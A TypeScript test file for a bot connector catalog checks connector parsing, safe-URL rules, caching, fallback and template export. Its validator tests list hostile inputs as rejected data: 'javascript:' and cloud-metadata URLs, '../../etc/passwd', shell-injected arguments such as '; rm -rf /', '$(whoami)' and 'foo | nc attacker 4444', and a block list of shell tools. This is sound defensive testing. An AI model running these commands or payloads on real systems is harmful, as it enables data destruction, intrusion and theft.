import assert from "node:assert/strict";
import type { IncomingMessage, ServerResponse } from "node:http";
import { test } from "node:test";
import {
  buildCatalogPrUrl,
  CATALOG_TEMPLATE_SCHEMA_VERSION,
  connectorIconUrl,
  exportBotAsTemplate,
  getBundledCatalogFallback,
  isSafeCatalogHttpsUrl,
  isSafeStdioArg,
  isSafeStdioCommand,
  parseCatalogConnector,
  parseCatalogIndex,
  type CatalogHttpConnector,
  parseCatalogTemplate,
  TEMPLATE_CATEGORIES,
  templateToBotCreatePayload,
} from "../shared/catalog.mts";
import { createCatalogService } from "./catalog.mts";
import { createCatalogRoutes } from "./routes/catalog.mts";

test("bundled catalog-fallback.json validates strictly with all official connectors, community connectors, and 14+ templates across 7 categories", () => {
  const index = getBundledCatalogFallback();
  assert.equal(index.schemaVersion, "threebot-catalog-v1");
  assert.equal(index.catalogRepo, "swk-tools/threebot-catalog");

  const expectedOfficial: Record<string, string> = {
    github: "https://api.githubcopilot.com/mcp/",
    notion: "https://mcp.notion.com/mcp",
    tuyo: "https://mcp.tuyo.com/mcp",
    linear: "https://mcp.linear.app/mcp",
    figma: "https://mcp.figma.com/mcp",
    stripe: "https://mcp.stripe.com",
    cloudflare: "https://docs.mcp.cloudflare.com/mcp",
    vercel: "https://mcp.vercel.com",
    sentry: "https://mcp.sentry.dev/mcp",
    atlassian: "https://mcp.atlassian.com/v1/mcp",
    supabase: "https://mcp.supabase.com/mcp",
  };
  for (const [id, expectedUrl] of Object.entries(expectedOfficial)) {
    const connector = index.connectors.find((c) => c.id === id);
    assert.ok(connector, `official connector "${id}" exists`);
    assert.equal(connector.trustTier, "official-http-oauth");
    assert.equal(connector.transport, "http");
    assert.equal(connector.requiresReview, false);
    assert.equal(connector.url, expectedUrl);
  }

  const expectedCommunity = [
    "filesystem",
    "postgres-readonly",
    "sqlite",
    "playwright",
    "memory",
    "slack",
    "google-drive",
  ];
  for (const id of expectedCommunity) {
    const connector = index.connectors.find((c) => c.id === id);
    assert.ok(connector, `community stdio connector "${id}" exists`);
    assert.equal(connector.trustTier, "community-stdio");
    assert.equal(connector.transport, "stdio");
    assert.equal(connector.requiresReview, true);
    assert.ok(connector.command.length > 0);
    assert.ok(Array.isArray(connector.args));
    assert.ok(Array.isArray(connector.env));
  }

  assert.ok(index.templates.length >= 14, `expected at least 14 templates, got ${index.templates.length}`);
  const connectorIds = new Set(index.connectors.map((c) => c.id));
  for (const category of TEMPLATE_CATEGORIES) {
    const inCat = index.templates.filter((t) => t.category === category);
    assert.ok(inCat.length >= 2, `category ${category} has at least 2 templates`);
  }
  for (const tpl of index.templates) {
    assert.equal(tpl.schemaVersion, CATALOG_TEMPLATE_SCHEMA_VERSION);
    assert.equal(tpl.starterPrompts.length, 3);
    for (const cid of tpl.recommendedConnectors) {
      assert.ok(connectorIds.has(cid), `${tpl.id} references unknown connector ${cid}`);
    }
    const payload = templateToBotCreatePayload(tpl);
    assert.ok(payload.name.length > 0);
    assert.ok(payload.instructions.includes("## What this Bot does"));
  }
});

test("connector brand icons: icon/iconUrl parse when safe, are dropped (not fatal) when unsafe, and resolve to an HTTPS URL", () => {
  const base = {
    schemaVersion: "threebot-connector-v1", id: "acme", name: "Acme", description: "Acme tickets over remote MCP.", category: "Development",
    trustTier: "official-http-oauth", transport: "http", requiresReview: false, vendor: "Acme", homepage: "https://acme.com",
    docsUrl: "https://docs.acme.com", tags: ["tickets"], url: "https://mcp.acme.com/mcp", auth: { type: "oauth" },
  };
  const withBoth = parseCatalogConnector({ ...base, icon: "v1/icons/acme.svg", iconUrl: "https://cdn.acme.com/acme.svg" });
  assert.equal(withBoth.icon, "v1/icons/acme.svg");
  assert.equal(withBoth.iconUrl, "https://cdn.acme.com/acme.svg");
  assert.equal(connectorIconUrl(withBoth), "https://cdn.acme.com/acme.svg", "iconUrl wins");

  const repoOnly = parseCatalogConnector({ ...base, icon: "v1/icons/acme.svg" });
  assert.equal(repoOnly.iconUrl, undefined);
  assert.equal(connectorIconUrl(repoOnly), "https://raw.githubusercontent.com/swk-tools/threebot-catalog/main/v1/icons/acme.svg");

  for (const iconUrl of ["http://cdn.acme.com/a.svg", "javascript:alert(1)", "https://127.0.0.1/a.svg", "https://user:pw@acme.com/a.svg", "data:image/svg+xml,<svg/>", 42]) {
    const parsed = parseCatalogConnector({ ...base, iconUrl });
    assert.equal(parsed.iconUrl, undefined, `drops unsafe iconUrl ${String(iconUrl)}`);
  }
  for (const icon of ["../../etc/passwd", "v1/icons/../x.svg", "/v1/icons/acme.svg", "v1/icons/Acme.svg", "https://x.com/a.svg"]) {
    assert.equal(parseCatalogConnector({ ...base, icon }).icon, undefined, `drops unsafe icon ${icon}`);
  }
  const bare = parseCatalogConnector(base);
  assert.ok(!("icon" in bare) && !("iconUrl" in bare));
  assert.equal(connectorIconUrl(bare), undefined);

  // The bundled offline snapshot carries an icon for every connector, on the catalog's raw host.
  for (const connector of getBundledCatalogFallback().connectors) {
    assert.equal(connector.icon, `v1/icons/${connector.id}.svg`);
    assert.equal(connectorIconUrl(connector), `https://raw.githubusercontent.com/swk-tools/threebot-catalog/main/v1/icons/${connector.id}.svg`);
  }
});

test("auth registration fields: dynamic by default, manual carries its secret requirement and setup page, bad ones are dropped", () => {
  const base = {
    schemaVersion: "threebot-connector-v1", id: "asana", name: "Asana", description: "Asana tasks over the hosted MCP server.", category: "Data",
    trustTier: "official-http-oauth", transport: "http", requiresReview: false, vendor: "Asana", homepage: "https://asana.com",
    docsUrl: "https://developers.asana.com", tags: ["tasks"], url: "https://mcp.asana.com/mcp", auth: { type: "oauth" },
  };
  const parseHttp = (raw: unknown) => parseCatalogConnector(raw) as CatalogHttpConnector;
  const setupUrl = "https://developers.asana.com/docs/connecting-mcp-clients-to-asanas-v2-server";

  // Every shipped entry stays as it is: no registration fields means dynamic registration.
  const dynamic = parseHttp(base);
  assert.equal(dynamic.transport, "http");
  assert.equal(dynamic.auth.clientRegistration, undefined);
  assert.equal(dynamic.auth.clientSecretRequired, undefined);
  assert.equal(dynamic.auth.setupUrl, undefined);
  assert.equal(parseHttp({ ...base, auth: { type: "oauth", clientRegistration: "dynamic" } }).auth.clientRegistration, undefined);

  const manual = parseHttp({ ...base, auth: { type: "oauth", clientRegistration: "manual", clientSecretRequired: true, setupUrl, note: "  Create an OAuth app.  " } });
  assert.deepEqual(manual.auth, { type: "oauth", note: "Create an OAuth app.", clientRegistration: "manual", clientSecretRequired: true, setupUrl });

  // A manual client that needs no secret says so by leaving the flag out.
  const noSecret = parseHttp({ ...base, auth: { type: "oauth", clientRegistration: "manual", setupUrl } });
  assert.equal(noSecret.auth.clientRegistration, "manual");
  assert.equal(noSecret.auth.clientSecretRequired, undefined);

  // Bad optional fields are dropped, never fatal: one bad entry must not take the whole catalog offline.
  for (const badSetupUrl of ["http://developers.asana.com/apps", "javascript:alert(1)", "https://127.0.0.1/setup", "https://user:pw@asana.com/setup", 42]) {
    const parsed = parseHttp({ ...base, auth: { type: "oauth", clientRegistration: "manual", setupUrl: badSetupUrl } });
    assert.equal(parsed.auth.clientRegistration, "manual", "still manual without a usable link");
    assert.equal(parsed.auth.setupUrl, undefined, `drops unsafe setupUrl ${String(badSetupUrl)}`);
  }
  const notManual = parseHttp({ ...base, auth: { type: "oauth", clientRegistration: "pkce-elsewhere", clientSecretRequired: true, setupUrl } });
  assert.deepEqual(notManual.auth, { type: "oauth" }, "an unknown registration mode is dynamic, and its fields go with it");
  const bearer = parseHttp({ ...base, auth: { type: "bearer", clientRegistration: "manual", clientSecretRequired: true, setupUrl } });
  assert.deepEqual(bearer.auth, { type: "bearer" }, "registration only applies to OAuth");

  // The fields are additive: an index carrying them still parses whole.
  const index = parseCatalogIndex({ schemaVersion: "threebot-catalog-v1", catalogRepo: "swk-tools/threebot-catalog", connectors: [{ ...base, auth: { type: "oauth", clientRegistration: "manual", clientSecretRequired: true, setupUrl } }], templates: [] });
  assert.equal((index.connectors[0] as CatalogHttpConnector).auth.clientRegistration, "manual");
});

test("strict URL validation rejects javascript:, file:, http:, credentials, loopback, private IP, and cloud metadata URLs", () => {
  const allowed = [
    "https://api.githubcopilot.com/mcp/",
    "https://mcp.tuyo.com/mcp",
    "https://mcp.stripe.com",
    "https://raw.githubusercontent.com/swk-tools/threebot-catalog/main/v1/index.json",
  ];
  for (const url of allowed) {
    assert.equal(isSafeCatalogHttpsUrl(url), true, `expected safe URL: ${url}`);
  }

  const forbidden = [
    "javascript:alert(1)",
    "file:///etc/passwd",
    "http://mcp.stripe.com",
    "data:text/html,<script>alert(1)</script>",
    "ftp://files.example.com/mcp",
    "https://user:secret@mcp.example.com/mcp",
    "https://localhost/mcp",
    "https://sub.localhost/mcp",
    "https://127.0.0.1/mcp",
    "https://127.0.0.1:8443/mcp",
    "https://169.254.169.254/latest/meta-data/",
    "https://metadata.google.internal/computeMetadata/v1/",
    "https://10.0.0.1/mcp",
    "https://172.16.0.5/mcp",
    "https://192.168.1.10/mcp",
    "https://0.0.0.0/mcp",
    "https://[::1]/mcp",
    "https://[::ffff:127.0.0.1]/mcp",
    "https://[::ffff:169.254.169.254]/mcp",
    "https://[fe80::1]/mcp",
    "https://[fd00::1]/mcp",
    "https://internal-db.local/mcp",
    "https://service.internal/mcp",
    "https://intranet/mcp",
    "https://mcp.example.com/mcp\nX-Injected: true",
  ];
  for (const url of forbidden) {
    assert.equal(isSafeCatalogHttpsUrl(url), false, `expected rejected URL: ${url}`);
  }
});

test("strict stdio command/arg validation blocks shell injection and enforces requiresReview", () => {
  assert.equal(isSafeStdioCommand("npx"), true);
  assert.equal(isSafeStdioCommand("uvx"), true);
  for (const badCmd of ["sh", "bash", "cmd.exe", "powershell", "/bin/sh", "npx;id", "curl"]) {
    assert.equal(isSafeStdioCommand(badCmd), false, `expected rejected command: ${badCmd}`);
  }

  assert.equal(isSafeStdioArg("@modelcontextprotocol/server-postgres"), true);
  assert.equal(isSafeStdioArg("--db-path"), true);
  for (const badArg of ["; rm -rf /", "$(whoami)", "`id`", "foo | nc attacker 4444", "a && b", "line1\nline2", "a>b"]) {
    assert.equal(isSafeStdioArg(badArg), false, `expected rejected arg: ${badArg}`);
  }

  const sampleStdio = getBundledCatalogFallback().connectors.find((c) => c.id === "filesystem")!;
  assert.throws(
    () => parseCatalogConnector({ ...sampleStdio, requiresReview: false }),
    /requiresReview: true/,
  );
  assert.throws(
    () => parseCatalogConnector({ ...sampleStdio, args: ["-y", "pkg; whoami"] }),
    /shell metacharacters/,
  );

  const sampleHttp = getBundledCatalogFallback().connectors.find((c) => c.id === "github")!;
  assert.throws(
    () => parseCatalogConnector({ ...sampleHttp, url: "javascript:alert(1)" }),
    /public HTTPS URL/,
  );
  assert.throws(
    () => parseCatalogConnector({ ...sampleHttp, url: "https://169.254.169.254/latest/meta-data/" }),
    /public HTTPS URL/,
  );

  const sampleTemplate = getBundledCatalogFallback().templates[0];
  assert.throws(
    () => parseCatalogTemplate({ ...sampleTemplate, schemaVersion: "threebot-template-v1" }),
    /threebot-template-v2/,
  );
  assert.throws(
    () => parseCatalogTemplate({ ...sampleTemplate, starterPrompts: ["Only one prompt here"] }),
    /exactly 3 prompts/,
  );
  assert.throws(
    () => parseCatalogIndex({ ...getBundledCatalogFallback(), connectors: [sampleHttp, sampleHttp] }),
    /Duplicate connector id/,
  );
});

test("catalog service caches for 15m TTL, sends ETag / handles 304, and falls back on malicious remote payload or offline error", async () => {
  const validIndex = getBundledCatalogFallback();
  let clock = 1_700_000_000_000;
  const seenHeaders: Array<Record<string, string>> = [];
  let mode: "ok" | "not-modified" | "malicious" | "offline" = "ok";

  const service = createCatalogService({
    ttlMs: 15 * 60 * 1000,
    now: () => clock,
    fetchImpl: async (_input, init) => {
      seenHeaders.push({ ...((init?.headers ?? {}) as Record<string, string>) });
      if (mode === "offline") throw new Error("ENOTFOUND raw.githubusercontent.com");
      if (mode === "not-modified") {
        return new Response(null, { status: 304, headers: { etag: '"v1-etag"' } });
      }
      if (mode === "malicious") {
        const poisoned = structuredClone(validIndex);
        const firstHttp = poisoned.connectors.find((c) => c.transport === "http")!;
        if (firstHttp.transport === "http") firstHttp.url = "javascript:alert(document.cookie)";
        return new Response(JSON.stringify(poisoned), { status: 200, headers: { "content-type": "application/json" } });
      }
      return new Response(JSON.stringify(validIndex), {
        status: 200,
        headers: { "content-type": "application/json", etag: '"v1-etag"' },
      });
    },
  });

  // 1. Fresh remote fetch
  const first = await service.getCatalog();
  assert.equal(first.source, "remote");
  assert.equal(first.stale, false);
  assert.equal(first.etag, '"v1-etag"');
  assert.equal(seenHeaders.length, 1);

  // 2. Within TTL -> served from cache without hitting fetch
  clock += 5 * 60 * 1000;
  const cached = await service.getCatalog();
  assert.equal(cached.source, "cache");
  assert.equal(cached.stale, false);
  assert.equal(seenHeaders.length, 1);

  // 3. Past TTL -> sends If-None-Match and honors 304 Not Modified
  clock += 11 * 60 * 1000;
  mode = "not-modified";
  const revalidated = await service.getCatalog();
  assert.equal(revalidated.source, "cache");
  assert.equal(revalidated.stale, false);
  assert.equal(seenHeaders.length, 2);
  assert.equal(seenHeaders[1]["if-none-match"], '"v1-etag"');

  // 4. Malicious remote payload on fresh cold service -> rejected, falls back to bundled snapshot
  service.resetCache();
  mode = "malicious";
  const poisonedFallback = await service.getCatalog();
  assert.equal(poisonedFallback.source, "fallback");
  assert.equal(poisonedFallback.stale, true);
  assert.match(poisonedFallback.fallbackReason ?? "", /schema validation/i);
  assert.equal(poisonedFallback.index.connectors.find((c) => c.id === "github")?.transport, "http");

  // 5. Offline network error -> automatic fallback to bundled offline snapshot
  service.resetCache();
  mode = "offline";
  const offline = await service.getCatalog();
  assert.equal(offline.source, "fallback");
  assert.equal(offline.stale, true);
  assert.equal(offline.index.counts.connectors, validIndex.counts.connectors);
  assert.equal(offline.index.counts.templates, validIndex.counts.templates);

  // 6. Refuses unsafe remote catalog URL at construction time
  assert.throws(() => createCatalogService({ url: "http://169.254.169.254/index.json" }), /public HTTPS URL/);
});

test("catalog HTTP routes serve /api/catalog, filtered connectors/templates, and redacted export-template with PR URL", async () => {
  const catalog = createCatalogService({
    fetchImpl: async () => {
      throw new Error("offline");
    },
  });

  const invoke = async (method: string, pathWithQuery: string, body?: unknown) => {
    let status = 0;
    let payload: unknown = null;
    const routes = createCatalogRoutes({
      catalog,
      send: (_res, code, data) => {
        status = code;
        payload = data;
      },
      readBody: async () => body,
      requireJson: () => {},
    });
    const req = { method, headers: {} } as IncomingMessage;
    const res = {} as ServerResponse;
    const handled = await routes.handle(req, res, new URL(`http://127.0.0.1:3780${pathWithQuery}`));
    return { handled, status, payload: payload as Record<string, any> };
  };

  const full = await invoke("GET", "/api/catalog");
  assert.equal(full.handled, true);
  assert.equal(full.status, 200);
  assert.equal(full.payload.source, "fallback");
  assert.ok(full.payload.index.templates.length >= 14);

  const financeConnectors = await invoke("GET", "/api/catalog/connectors?trustTier=official-http-oauth&category=Finance");
  assert.equal(financeConnectors.status, 200);
  assert.deepEqual(
    financeConnectors.payload.connectors.map((c: { id: string }) => c.id).sort(),
    ["stripe", "tuyo"],
  );

  const engTemplates = await invoke("GET", "/api/catalog/templates?category=Engineering&q=security");
  assert.equal(engTemplates.status, 200);
  assert.deepEqual(
    engTemplates.payload.templates.map((t: { id: string }) => t.id),
    ["pr-security-reviewer"],
  );

  // Export template scrubs secrets and produces pre-filled GitHub PR URL
  const exported = await invoke("POST", "/api/catalog/export-template", {
    name: "Release Guard",
    tagline: "Checks release tags and changelogs",
    category: "Engineering",
    shape: "object:shield",
    color: "blue",
    does: "Inspect diffs using token ghp_1234567890abcdefghij123456 and verify tests pass.",
    doesNot: "Never push secrets like api_key=supersecretvalue123 without approval.",
    style: "Direct and factual.",
    recommendedConnectors: ["github", "linear"],
    recommendedSkills: ["code-review"],
    author: { name: "Alex", handle: "@alex" },
  });
  assert.equal(exported.status, 200);
  assert.equal(exported.payload.filename, "release-guard.threebot.json");
  assert.equal(exported.payload.redacted, true);
  assert.equal(exported.payload.template.schemaVersion, "threebot-template-v2");
  assert.equal(exported.payload.json.includes("ghp_1234567890"), false);
  assert.equal(exported.payload.json.includes("supersecretvalue123"), false);
  assert.match(exported.payload.prUrl, /^https:\/\/github\.com\/swk-tools\/threebot-catalog\/new\/main\?/);
  const prParams = new URL(exported.payload.prUrl).searchParams;
  assert.equal(prParams.get("filename"), "templates/release-guard.json");
  assert.equal(JSON.parse(prParams.get("value") ?? "{}").schemaVersion, "threebot-template-v2");

  // Bad request returns 400
  const bad = await invoke("POST", "/api/catalog/export-template", { tagline: "missing name" });
  assert.equal(bad.status, 400);

  // Direct helper parity check
  const direct = exportBotAsTemplate({ name: "My Custom Bot", shape: "gem", color: "teal" });
  assert.equal(direct.template.schemaVersion, "threebot-template-v2");
  assert.match(buildCatalogPrUrl(direct.template), /^https:\/\/github\.com\/swk-tools\/threebot-catalog\/new\/main\?/);
});
